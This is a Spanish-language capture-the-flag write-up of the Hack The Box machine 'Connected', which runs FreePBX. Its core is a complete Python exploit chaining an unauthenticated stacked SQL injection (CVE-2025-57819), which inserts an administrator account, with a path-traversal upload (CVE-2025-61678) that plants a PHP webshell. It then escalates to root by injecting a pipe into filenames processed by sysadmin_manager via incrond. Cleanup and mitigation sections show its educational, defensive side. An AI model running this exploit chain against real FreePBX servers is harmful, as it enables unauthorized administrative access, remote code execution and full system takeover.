---
Estado: Completada
Plataforma: HackTheBox
SO: Linux (CentOS 7)
Dificultad: Easy
VectorInicial: FreePBX CVE-2025-57819 y CVE-2025-61678
ServicioInicial: FreePBX 16.0.40.7
PuertoInicial: 80
Usuario: asterisk
Privesc: Inyección de comandos en parámetros de sysadmin_manager ejecutado por incrond
Tecnicas:
  - GoMap
  - fingerprinting
  - stacked SQLi
  - creación de administrador
  - path traversal
  - arbitrary file upload
  - webshell
  - incrond
  - command injection
Herramientas: gomap 2.6.0, curl, Python, requests
Fecha: 2026-11-05
---
<img width="376" alt="Connected" src="img/connected.png" />

# Connected — Hack The Box

| Dato | Valor |
| --- | --- |
| Sistema | CentOS 7, kernel 5.4.239 |
| Dificultad | Easy |
| IP asignada | `10.129.195.232` |
| Host virtual | `connected.htb` |
| Aplicación | FreePBX `16.0.40.7` |
| Usuario inicial | `asterisk` (`uid=999`) |

## Flags

| Flag | Ruta | Valor |
| --- | --- | --- |
| Usuario | `/home/asterisk/user.txt` | `[flag omitida]` |
| Root | `/root/root.txt` | `[flag omitida]` |

## Resumen de la ruta

```text
FreePBX 16.0.40.7
  → CVE-2025-57819: stacked SQLi sin autenticación
  → creación de administrador en ampusers
  → login en FreePBX
  → CVE-2025-61678: path traversal en upload_cust_fw
  → webshell PHP como asterisk
  → user.txt
  → incrond ejecuta sysadmin_manager como root
  → nombre ucp.logrotate.<params> controlado por asterisk
  → hook UCP firmado y válido
  → system("$hookfile $params") sin escapeshellarg
  → pipe en params → comando como root
  → root.txt
```

## Preparación

Se necesita Kali Linux conectada a la VPN de Hack The Box, Python 3, `requests`, `curl` y GoMap. La IP cambia al reiniciar la instancia.

```bash
export TARGET=10.129.195.232
echo "$TARGET connected.htb" | sudo tee -a /etc/hosts

python3 -m venv connected-venv
connected-venv/bin/pip install requests
```

GoMap puede instalarse desde su repositorio oficial:

```bash
go install github.com/NexusFireMan/gomap/v2@latest
gomap -v
```

## Enumeración

### Escaneo completo con GoMap

```bash
mkdir connected && cd connected
gomap -s -p - --format json --out scan-all.json "$TARGET"
```

GoMap `2.6.0` encontró tres puertos TCP abiertos:

| Puerto | Servicio | Versión observada |
| --- | --- | --- |
| 22 | SSH | OpenSSH 7.4 |
| 80 | HTTP | Apache 2.4.6, PHP 7.4.16 |
| 443 | HTTPS | Apache 2.4.6, PHP 7.4.16 |

Los otros 65.532 puertos agotaron el timeout de GoMap. Se registraron como filtrados, no como cerrados.

### Aplicación web

```bash
curl -sSI "http://$TARGET/"
curl -sS --resolve connected.htb:80:$TARGET \
  -L http://connected.htb/admin/config.php -o freepbx.html
grep -o 'load_version=[0-9.]*' freepbx.html | sort -u
```

Resultado:

```text
Location: http://connected.htb/
load_version=16.0.40.7
```

El certificado TLS era autofirmado, con CN `pbxconnect`. HTTPS sufrió timeouts reproducibles durante peticiones grandes, por lo que la explotación se hizo por HTTP enviando `Host: connected.htb`.

## Acceso inicial: CVE-2025-57819 y CVE-2025-61678

La cadena combina dos fallos del módulo Endpoint:

1. **CVE-2025-57819:** el parámetro `brand` del loader AJAX permite stacked SQLi sin autenticación. Se inserta una fila de administrador en `asterisk.ampusers`.
2. **CVE-2025-61678:** tras autenticarse, `upload_cust_fw` acepta traversal en `fwbrand` y escribe el firmware fuera del directorio esperado. Se deposita una webshell PHP bajo `/var/www/html`.

### PoC autocontenida

Guardar como `freepbx_chain.py`. Hay que cambiar `TARGET` si la instancia usa otra IP.

```python
#!/usr/bin/env python3
import argparse, hashlib, json, random, string
from pathlib import Path
import requests

TARGET = "10.129.195.232"
BASE = f"http://{TARGET}"
VHOST = "connected.htb"
STATE = Path("freepbx-state.json")

def rnd(n):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

def hx(value):
    return "0x" + value.encode().hex()

def session():
    s = requests.Session()
    s.headers.update({"Host": VHOST, "User-Agent": "Mozilla/5.0"})
    return s

def sqli(s, payload):
    return s.get(BASE + "/admin/ajax.php", params={
        "module": r"FreePBX\modules\endpoint\ajax",
        "command": "model", "template": "x", "model": "model",
        "brand": payload,
    }, timeout=30)

def run(st, command):
    r = requests.get(st["shell_url"], params={"cmd": command},
                     headers={"Host": VHOST}, timeout=45)
    return r.status_code, r.text.replace("<pre>", "").replace("</pre>", "")

def exploit():
    s = session()
    st = {
        "user": "lab_" + rnd(8),
        "password": rnd(18),
        "shell_dir": "lab" + rnd(10),
        "shell_name": "lab" + rnd(8) + ".php",
    }
    st["shell_url"] = f'{BASE}/{st["shell_dir"]}/{st["shell_name"]}'
    digest = hashlib.sha1(st["password"].encode()).hexdigest()

    sqli(s, "x'; INSERT INTO asterisk.ampusers "
            "(username,password_sha1,sections) VALUES "
            f"({hx(st['user'])},{hx(digest)},0x2a)-- -")

    s.get(BASE + "/admin/config.php", timeout=30)
    r = s.post(BASE + "/admin/config.php",
               data={"username": st["user"], "password": st["password"]},
               timeout=30)
    if "Logout" not in r.text and "Dashboard" not in r.text:
        raise SystemExit("No se pudo iniciar sesión con el administrador insertado")

    php = b'<?php if(isset($_REQUEST["cmd"])){echo "<pre>";system($_REQUEST["cmd"]);echo "</pre>";} ?>'
    files = {
        "dzuuid": (None, "61764db7-fb17-44cf-aac3-ae65f7819cf0"),
        "dzchunkindex": (None, "0"),
        "dztotalfilesize": (None, str(len(php))),
        "dzchunksize": (None, "2000000"),
        "dztotalchunkcount": (None, "1"),
        "dzchunkbyteoffset": (None, "0"),
        "fwbrand": (None, f'../../../var/www/html/{st["shell_dir"]}'),
        "fwmodel": (None, "1"), "fwversion": (None, "1"),
        "file": (st["shell_name"], php, "application/x-php"),
    }
    s.post(BASE + "/admin/ajax.php?module=endpoint&command=upload_cust_fw",
           files=files, headers={"X-Requested-With": "XMLHttpRequest"},
           timeout=45)
    code, output = run(st, "id")
    if code != 200 or "uid=" not in output:
        raise SystemExit("La webshell no quedó accesible")
    STATE.write_text(json.dumps(st, indent=2))
    print(st["shell_url"])
    print(output.strip())

def command(value):
    st = json.loads(STATE.read_text())
    code, output = run(st, value)
    print(f"HTTP {code}\n{output}")

def cleanup():
    st = json.loads(STATE.read_text())
    run(st, f"rm -rf -- /var/www/html/{st['shell_dir']}")
    s = session()
    sqli(s, f"x'; DELETE FROM asterisk.ampusers "
            f"WHERE username={hx(st['user'])}-- -")
    r = requests.get(st["shell_url"], headers={"Host": VHOST}, timeout=30)
    print(f"Webshell después de limpiar: HTTP {r.status_code}")
    STATE.unlink(missing_ok=True)

p = argparse.ArgumentParser()
sp = p.add_subparsers(dest="action", required=True)
sp.add_parser("exploit")
c = sp.add_parser("cmd"); c.add_argument("command")
sp.add_parser("cleanup")
a = p.parse_args()
{"exploit": exploit, "cmd": lambda: command(a.command), "cleanup": cleanup}[a.action]()
```

Ejecución:

```bash
connected-venv/bin/python freepbx_chain.py exploit
connected-venv/bin/python freepbx_chain.py cmd 'id; hostname; uname -a'
```

Resultado validado:

```text
uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
connected
Linux connected 5.4.239-1.el7.elrepo.x86_64 ...
```

La flag de usuario era legible directamente:

```bash
connected-venv/bin/python freepbx_chain.py cmd \
  'cat /home/asterisk/user.txt'
```

## Escalada de privilegios

### Enumeración de incrond

```bash
connected-venv/bin/python freepbx_chain.py cmd \
  'ps aux | grep [i]ncrond; cat /etc/incron.d/sysadmin'
```

```text
root  756  ... /usr/sbin/incrond
/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

El directorio observado pertenece a `asterisk`:

```text
drwxrwxr-x asterisk asterisk /var/spool/asterisk/incron
```

`sysadmin_manager` interpreta nombres con el formato `modulo.hook.parametros`, valida la firma PGP y el SHA-256 del hook, pero termina concatenando una cadena controlada en un shell:

```php
if (preg_match('/[`\'"$><&;]/', $params)) {
    exit;
}

system("$hookfile $params");
```

El filtro bloquea varios metacaracteres, pero no `|`. El hook firmado `ucp/hooks/logrotate` es ejecutable y válido. Un nombre como este provoca que root ejecute el hook y después el comando situado tras el pipe:

```text
ucp.logrotate.|touch oc-root-marker
```

### Extracción mínima de root.txt

No se necesitó reverse shell. Como el proceso root trabaja con `/` como directorio actual y el nombre de un fichero no puede contener `/`, se usó `tar -C root root.txt` para copiar únicamente la flag a un archivo legible en `/`:

```bash
connected-venv/bin/python freepbx_chain.py cmd \
  'name="ucp.logrotate.|tar cf oc-root-flag.tar -C root root.txt"; : > "/var/spool/asterisk/incron/$name"'

sleep 5

connected-venv/bin/python freepbx_chain.py cmd \
  'tar xf /oc-root-flag.tar -O root.txt'
```

El archivo `/oc-root-flag.tar` quedó creado por root y contenía la flag esperada.

## Vía DAHDI observada pero no usada

También existía esta tabla:

```text
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
```

`sysadmin_dahdi_restart` reinicia DAHDI y `/etc/init.d/dahdi` carga `/etc/dahdi/init.conf`, que era escribible por `asterisk`. Aunque es la ruta prevista por la máquina, la tabla `legacy` de esta instancia no reaccionó a eventos de escritura durante la sesión. Se restauró el archivo byte por byte y se verificó su SHA-256 original:

```text
63bd0881873dc5985fc082f7586d8edc751c31ec715982944ddad1f985defdb5
```

No se presenta esa hipótesis como explotación validada; la escalada confirmada fue la inyección de parámetros en `sysadmin_manager`.

## Limpieza

Primero se elimina el artefacto creado por root mediante el mismo hook:

```bash
connected-venv/bin/python freepbx_chain.py cmd \
  'name="ucp.logrotate.|rm -f oc-root-flag.tar oc-root-marker"; : > "/var/spool/asterisk/incron/$name"'
sleep 5
```

Después se elimina la webshell y la cuenta temporal:

```bash
connected-venv/bin/python freepbx_chain.py cleanup
```

Validaciones realizadas al cerrar:

- La webshell devolvía HTTP `404`.
- La fila temporal se eliminó de `ampusers` mediante la misma SQLi.
- `/etc/dahdi/init.conf` volvió a 771 bytes y al SHA-256 original.
- No quedaron artefactos `oc-*` en `/` ni `/tmp`.

## Mitigaciones

1. Actualizar FreePBX y el módulo Endpoint a versiones corregidas para CVE-2025-57819 y CVE-2025-61678.
2. Restringir la interfaz administrativa por red y exigir autenticación antes de cargar el módulo Endpoint.
3. Validar y normalizar `fwbrand`; rechazar cualquier ruta que escape del directorio de firmware.
4. No construir órdenes de shell por concatenación. Ejecutar el hook con un vector de argumentos o aplicar `escapeshellarg()` a cada parámetro.
5. Aplicar una allowlist estricta por hook y eliminar metacaracteres como `|`, `(`, `)`, `\\` y saltos de línea.
6. Evitar que la cuenta del servicio sea propietaria de configuraciones o directorios observados por tareas root.

## Referencias

- https://github.com/freepbx/security-reporting/security/advisories/ghsa-m42g-xg4c-5f3h
- https://nvd.nist.gov/vuln/detail/CVE-2025-57819
- https://nvd.nist.gov/vuln/detail/CVE-2025-61678
- https://github.com/0xEhab/FreePBX-CVE-2025-57819-RCE
- https://linux.die.net/man/5/incrontab
